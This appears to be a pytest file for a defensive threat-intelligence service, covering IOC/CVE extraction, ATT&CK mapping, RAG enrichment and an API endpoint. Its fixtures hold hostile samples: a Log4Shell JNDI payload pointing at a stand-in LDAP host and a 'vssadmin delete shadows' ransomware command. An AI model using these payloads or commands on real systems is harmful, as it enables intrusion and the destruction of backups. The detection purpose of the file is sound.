"""Offline tests for deterministic IOC/CVE extraction, local NVD/CISA-KEV
enrichment, MITRE ATT&CK signature mapping, RAG injection, and REST API."""
import io
from pathlib import Path

from fastapi.testclient import TestClient

from core import threat_intel, rag, vectorstore, store

REPO_ROOT = Path(__file__).resolve().parent.parent.parent


def test_extract_iocs_filters_masks_and_filenames():
    sample = (
        "ip address 203.0.113.5 255.255.255.0\n"
        "syslog_server: 0.0.0.0\n"
        "C2: 185.220.101.47 domain cdn-update-telemetry.xyz\n"
        "Attachment: payload.ps1 shell.jsp\n"
        "SHA256: 4a7f2c9e8b1d3a6f5e0c2b4d8a9f1e3c7b5d2a4f6e8c0b1d3a5f7e9c2b4d6a8f\n"
        "Vuln: cve-2023-38831 and CVE-2024-6387\n"
        "Forward: billing-audit@protonmail-secure-verify.cc\n"
        "AppID: d8f21b40-9e12-4c7a-8b11-3f9e2a10c441\n"
    )
    iocs = threat_intel.extract_iocs(sample)
    assert "203.0.113.5" in iocs["ipv4"]
    assert "185.220.101.47" in iocs["ipv4"]
    assert "255.255.255.0" not in iocs["ipv4"]
    assert "0.0.0.0" not in iocs["ipv4"]
    assert "cdn-update-telemetry.xyz" in iocs["domains"]
    assert "payload.ps1" not in iocs["domains"]
    assert "shell.jsp" not in iocs["domains"]
    assert iocs["cves"] == ["CVE-2023-38831", "CVE-2024-6387"]
    assert iocs["sha256"] == ["4a7f2c9e8b1d3a6f5e0c2b4d8a9f1e3c7b5d2a4f6e8c0b1d3a5f7e9c2b4d6a8f"]
    assert "billing-audit@protonmail-secure-verify.cc" in iocs["emails"]
    assert "d8f21b40-9e12-4c7a-8b11-3f9e2a10c441" in iocs["app_uuids"]


def test_cve_enrichment_known_and_unknown():
    enriched = threat_intel.enrich_cves(["CVE-2021-44228", "CVE-2024-6387", "CVE-2099-99999"])
    by_id = {c["cve_id"]: c for c in enriched}
    assert by_id["CVE-2021-44228"]["cvss"] == 10.0
    assert by_id["CVE-2021-44228"]["cisa_kev"] is True
    assert by_id["CVE-2024-6387"]["severity"] == "High"
    assert by_id["CVE-2099-99999"]["severity"] == "Unknown"


def test_detect_attack_techniques_on_ransomware_artefact():
    artefact = REPO_ROOT / "eval" / "datasets" / "artefacts" / "soc_incident_01_edr_ransomware.txt"
    text = artefact.read_text(encoding="utf-8")
    result = threat_intel.analyze_text(text)
    tech_ids = {t["technique_id"] for t in result["mitre_attack"]}
    assert {"T1059.001", "T1003.001", "T1021.002", "T1490", "T1486"}.issubset(tech_ids)
    assert "CVE-2023-38831" in result["iocs"]["cves"]
    assert "185.220.101.47" in result["iocs"]["ipv4"]


def test_detect_attack_techniques_on_webapp_and_cloud_artefacts():
    web_text = (REPO_ROOT / "eval" / "datasets" / "artefacts" / "soc_incident_02_webapp_c2.log").read_text(encoding="utf-8")
    web_res = threat_intel.analyze_text(web_text)
    web_ids = {t["technique_id"] for t in web_res["mitre_attack"]}
    assert {"T1190", "T1505.003", "T1110", "T1041"}.issubset(web_ids)
    assert {"CVE-2021-44228", "CVE-2024-6387"}.issubset(set(web_res["iocs"]["cves"]))

    cloud_text = (REPO_ROOT / "eval" / "datasets" / "artefacts" / "soc_incident_03_cloud_bec_exfil.json").read_text(encoding="utf-8")
    cloud_res = threat_intel.analyze_text(cloud_text)
    cloud_ids = {t["technique_id"] for t in cloud_res["mitre_attack"]}
    assert {"T1078", "T1114.003", "T1528", "T1530", "T1567"}.issubset(cloud_ids)


def test_rag_context_includes_enrichment_block():
    store.init_db()
    eng = store.create_engagement("IntelCo", "Enrichment RAG")
    vectorstore.add_user_document_chunks(
        eng["id"],
        "alert.log",
        ["2026-12-11 APACHE User-Agent: ${jndi:ldap://198.51.100.77:1389/Exploit} CVE-2021-44228"],
    )
    ctx = rag.build_context_block(eng["id"], "What happened in this alert?")
    assert "Automated Threat Intelligence & IOC/ATT&CK Enrichment" in ctx
    assert "CVE-2021-44228" in ctx
    assert "198.51.100.77" in ctx
    assert "T1190" in ctx


def test_threat_intel_api_endpoint():
    from server.app import app as server_app

    with TestClient(server_app) as client:
        assert client.get("/api/threat-intel/nonexistent").status_code == 404
        eng = client.post(
            "/engagements",
            json={"client_name": "SOC", "engagement_name": "Intel Endpoint"},
        ).json()
        client.post(
            "/upload",
            files={
                "file": (
                    "edr.txt",
                    io.BytesIO(b"cmd.exe /c vssadmin.exe delete shadows /all /quiet\nDstIP: 185.220.101.47\nCVE-2023-38831\n"),
                    "text/plain",
                )
            },
            data={"engagement_id": eng["id"]},
        )
        resp = client.get(f"/api/threat-intel/{eng['id']}")
        assert resp.status_code == 200
        body = resp.json()
        assert body["has_signals"] is True
        assert "185.220.101.47" in body["iocs"]["ipv4"]
        assert "CVE-2023-38831" in body["iocs"]["cves"]
        assert any(t["technique_id"] == "T1490" for t in body["mitre_attack"])
